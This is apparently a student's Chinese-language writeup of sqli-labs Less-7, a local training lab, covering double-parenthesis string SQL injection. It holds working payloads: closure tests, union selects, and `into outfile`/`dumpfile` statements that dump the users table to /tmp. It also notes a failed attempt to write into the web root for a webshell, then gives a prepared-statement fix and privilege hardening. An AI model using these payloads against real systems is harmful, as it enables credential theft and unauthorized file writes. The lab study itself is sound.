# sqli-labs Less-7 Writeup

- 日期：2026-12-21
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8.8 · sqli-labs
- 类型：双引号 + 双层括号字符型注入 + `outfile` 写文件
- 状态：已完成

## 1. 一句话结论

模板是 `id=(('$id'))`，闭合要补 `'))`，再加 `--+` 注释掉尾巴 `')) LIMIT 0,1`；页面只判有无结果，但可以用 `into outfile` 把查询结果写到服务器磁盘（本环境 `/tmp` 可写、Web 根目录不可写）。

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-7/?id=____`

关键代码：

```php
18  error_reporting(0);
22  $id=$_GET['id'];
31  $sql="SELECT * FROM users WHERE id=(('$id')) LIMIT 0,1";
32  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
33  $row = mysqli_fetch_array($result);
35  if($row) {
38      echo 'You are in.... Use outfile......';
42  } else {
45      echo 'You have an error in your SQL syntax';
46      //print_r(mysql_error());
```

我的理解：

- 与之前几关不同，else 分支会打印 `You have an error in your SQL syntax`：这时语法并没有错，只是条件不成立、查到 0 行（例如 `and 1=2`），`if($row)` 为假走到 else，打印的是写死的文案。
- 第 31 行模板是 `id=(('$id'))`，字符串外还套了两层括号，所以闭合要同时补引号和两个右括号 `'))`，再用 `--+` 剪掉尾巴。

## 3. 复现步骤

> 本关页面有三种表现，先分清再往下看：
> - `You are in.... Use outfile......`（200）= 查询有行
> - `You have an error in your SQL syntax`（200 完整页）= else 分支的**固定文案**，实际是查询 0 行，不是真报错
> - 只剩 Welcome、底部图片消失 = **500 断页**，PHP 抛异常中止，才是真的 SQL 语法错误
>
> 「参数」列只写 `id=` 后面的内容。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | You are in.... Use outfile...... | 页面正常；有结果也只显示固定句子，不打印列 |
| 2 | 单引号 | `1'` | 500 断页 | 字符串闭合了，但模板有两层括号没闭合，语法错误 |
| 3 | 单引号 + 两个右括号 | `1'))` | 500 断页 | 引号和两层括号都配上了，但页面尾巴 `')) LIMIT 0,1` 还挂在后面，多出 `'))` 失配 |
| 4 | 闭合 + 注释尾巴 | `1')) --+` | You are in.... Use outfile...... | 闭合符号是 `'))`；`--+` 把尾巴 `')) LIMIT 0,1` 注释掉，语法恢复 |
| 5 | 数结果列数 | `1')) order by 3 --+` | You are in.... Use outfile...... | 有第 3 列，正常 |
| 6 | 数结果列数 | `1')) order by 4 --+` | 500 断页 | 没有第 4 列 → 结果共 3 列（同一张 `users`） |
| 7 | union 验证 | `-1')) union select 1,2,3 --+` | You are in.... Use outfile...... | union 执行成功、有行，但页面不打印 1,2,3 |
| 8 | 试查库名 | `-1')) union select 1,database(),3 --+` | You are in.... Use outfile...... | 库名查到了也看不见 → 本关不能靠 union 回显拿数据 |
| 9 | 恒真条件 | `1')) and 1=1 --+` | You are in.... Use outfile...... | 条件为真，返回 id=1 一行 |
| 10 | 恒假条件 | `1')) and 1=2 --+` | You have an error in your SQL syntax（200） | 语法没错，只是 0 行走到 else 分支，页面文案固定成“语法错误”，别被它骗 |
| 11 | outfile 写 /tmp | `-1')) union select 1,2,3 into outfile '/tmp/l7_1.txt' --+` | 500 断页 | 页面崩了，但 Kali 的 `/tmp/l7_1.txt` 已生成，内容 `1<TAB>2<TAB>3` → **写盘成功**。500 的原因：`INTO OUTFILE` 的查询让 `mysqli_query` 返回 `true` 而不是结果集，第 33 行 `mysqli_fetch_array(true)` 在 PHP 8 抛 `TypeError` |
| 12 | dumpfile 对照 | `-1')) union select 1,2,3 into dumpfile '/tmp/l7_2.txt' --+` | 500 断页 | `/tmp/l7_2.txt` 内容为 `123`（无制表符、无换行）：`dumpfile` 原样写、只允许单行单列；`outfile` 会加列分隔符和换行、可多行 |
| 13 | outfile 导出用户表 | `-1')) union select 1,username,password from users into outfile '/tmp/l7_users.txt' --+` | 500 断页 | 生成 `/tmp/l7_users.txt`（215 字节、13 行，`1<TAB>用户名<TAB>密码`）→ 数据直接落盘，不依赖页面回显 |
| 14 | 写 web 根目录 | `-1')) union select 1,2,3 into outfile '/var/www/html/l7_1.txt' --+` | 500 断页，且文件未生成 | mysql 用户对 `/var/www/html`（root:root 755）没有写权限，报错 `Errcode: 13 Permission denied` → 本环境写不进 web 根目录，webshell 路线不通 |
| 15 | 验证写文件的前提 | `mysql -usqli -psqli -e "show grants for current_user();"`、`show variables like 'secure_file_priv';` | 见左 | `sqli` 账号被授予 `ALL PRIVILEGES ON *.*`（自带 `FILE` 权限）；`secure_file_priv` 为空（不限制目录）；mysql 用户对 `/tmp` 可写 → 三个条件都满足，唯独 web 目录权限挡住 |

## 4. 原理解释

1. 这关的模板是什么？为什么闭合要补 `'))` 两层？`1'` 和 `1'))` 分别卡在哪？
   答： id=(('$id'))，所以闭合要补 '))。少))和没有加--+注释掉后面的'))。
2. `1')) and 1=2 --+` 语法没错，为什么页面显示 `You have an error in your SQL syntax`？它和 500 断页有什么区别？
   答：这个由源码决定：`$row` 是 `mysqli_fetch_array()` 取出的第一行结果，`and 1=2` 条件不成立时查询返回 0 行，`$row` 为 `false`，`if($row)` 判断为假跳到 else，打印的就是那句固定文案 `You have an error in your SQL syntax`。
   500 断页是 SQL 语法真的有错（mysqli 抛异常中止，页面只剩 Welcome），而这种显示是语法正确、条件不成立、没有可打印输出——两者不要混。
3. outfile 明明写出成功，页面为什么是 500？这个 500 和前几关 SQL 语法错误的 500 是不是同一个原因？
   答：INTO OUTFILE 的查询返回 true（没有结果集），第 33 行 mysqli_fetch_array(true) 在 PHP 8 里抛 TypeError。文件在查询执行时就写好了，所以“页面断了”不等于“没成功”。
4. 写出文件需要满足哪些条件？为什么这关能写 `/tmp` 却不能写 `/var/www/html`？
   答：数据库账号有 FILE 权限；secure_file_priv 允许该目录；目录对数据库运行用户（这里是 mysql）可写。secure_file_priv 为空（无目录限制），/tmp 可写，所以能写 /tmp；但 /var/www/html 是 root:root 755，mysql 用户写不了（Errcode: 13 Permission denied）
5. `outfile` 和 `dumpfile` 有什么区别？
   答：outfile 自动加列分隔符（制表符）和换行，可多行；dumpfile 原样写、只能单行单列（测试里内容是 123 连在一起）。
6. 这关页面没有列回显，union 拿不到数据，但 outfile 能把数据写进文件——这算不算“拿到数据”？还有别的路吗？
   答：不算。页面没有回显，文件写在 /tmp，浏览器访问不到，只能证明“能写文件”。要拿到数据有两条路：一是把查询结果或 webshell 写进 Web 根目录再通过 URL 访问，本环境因 mysql 对 /var/www/html 无写权限被挡；二是走布尔盲注，闭合改成 ')) 后 and 1=1 与 and 1=2 页面不同，可用 Less-5 的脚本思路逐位取数。
7. 为什么同样是 `WHERE id = ?` 预处理就能防住 outfile 写文件？
   答：因为 union、into outfile 这些必须先成为 SQL 文本才会被解析。预处理先固定语句结构 WHERE id = ? LIMIT 1，? 只接收一个值，$id 里的任何符号都只能当 id 的值，造不出新子句，自然也就写不了文件。另外还要收紧 FILE 权限、设置 secure_file_priv、别让 Web 目录对数据库用户可写。

## 5. 漏洞根因与修复

- 根因（一句话）：第 31 行 `$sql="SELECT * FROM users WHERE id=(('$id')) LIMIT 0,1";` 把 URL 输入原样拼进字符串和括号里，补 `'))` 闭合、`--+` 剪掉尾巴后就能接上 `union`、`into outfile` 等语句；再加上页面不显示列，攻击者可以用 `outfile` 把数据写到服务器磁盘。
- 修复：预处理思路与 Less-1 相同，模板里的引号和括号都不用保留：

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'You are in.... Use outfile......';
} else {
    echo '用户不存在';
}
```

- 这关用预处理修复，除了改 SQL 之外还需要注意什么？
  我的回答：收紧 FILE 权限（不要给 `ALL PRIVILEGES ON *.*`，业务账号只授 `security.users` 的 `SELECT`），不能让 Web 目录对数据库用户可写；另外把 `secure_file_priv` 设为 `NULL` 或限定到专用目录，禁止任意目录导入导出。

## 6. 收获与遗留问题

- 收获：`outfile` 与 `dumpfile` 的区别（前者带分隔符和换行、可多行，后者原样写、只能单行单列）；这次的 500 和之前不一样——不是语法错，而是 `INTO OUTFILE` 让 `mysqli_query` 返回 `true`、`mysqli_fetch_array(true)` 抛 `TypeError`，文件已经写好；写文件要 `FILE` 权限、`secure_file_priv` 允许、目录可写三个条件同时满足。
- 回看：对于“预处理为什么能防住 outfile”还不太清晰，下次回看 4-7；可以用一句话记：`into outfile` 是 SQL 语法，只有被拼进语句文本才会被解析，预处理下 `?` 只收值、不进语法。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-7/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 判断闭合 | `1'`（500）/ `1'))`（500）/ `1')) --+`（You are in） |
| 数结果列数 | `1')) order by 3 --+`（正常）/ `1')) order by 4 --+`（500） |
| 验证 union | `-1')) union select 1,2,3 --+`（You are in，看不到列） |
| 恒真 / 恒假 | `1')) and 1=1 --+`（You are in）/ `1')) and 1=2 --+`（200 + 固定“语法错误”文案） |
| outfile 写盘 | `-1')) union select 1,2,3 into outfile '/tmp/l7_1.txt' --+`（页面 500，文件已生成） |
| dumpfile 写盘 | `-1')) union select 1,2,3 into dumpfile '/tmp/l7_2.txt' --+`（内容 `123`） |
| 导出用户表 | `-1')) union select 1,username,password from users into outfile '/tmp/l7_users.txt' --+` |
| 写 web 根目录 | `-1')) union select 1,2,3 into outfile '/var/www/html/l7_1.txt' --+`（Permission denied） |

要点备忘：
- 闭合方式：`'))` + `--+`（模板 `id=(('$id'))`，第 31 行字符串外有两层括号）
- ⚠️ 这关的坑：① `You have an error in your SQL syntax` 是 else 分支的固定文案，代表 0 行而不是 SQL 报错；② outfile 写成功时页面反而 500（`mysqli_query` 返回 `true` → `mysqli_fetch_array(true)` 抛 `TypeError`），别以为没写进去
- 页面判据：`You are in` = 有行；200 完整页 + 固定“语法错误”文案 = 0 行；500 断页（无底部图片）= 真语法错误或 TypeError
- 写文件三条件：`FILE` 权限 + `secure_file_priv` 允许目录 + 目录对 mysql 用户可写；本环境 `/tmp` 可写、`/var/www/html` 不可写
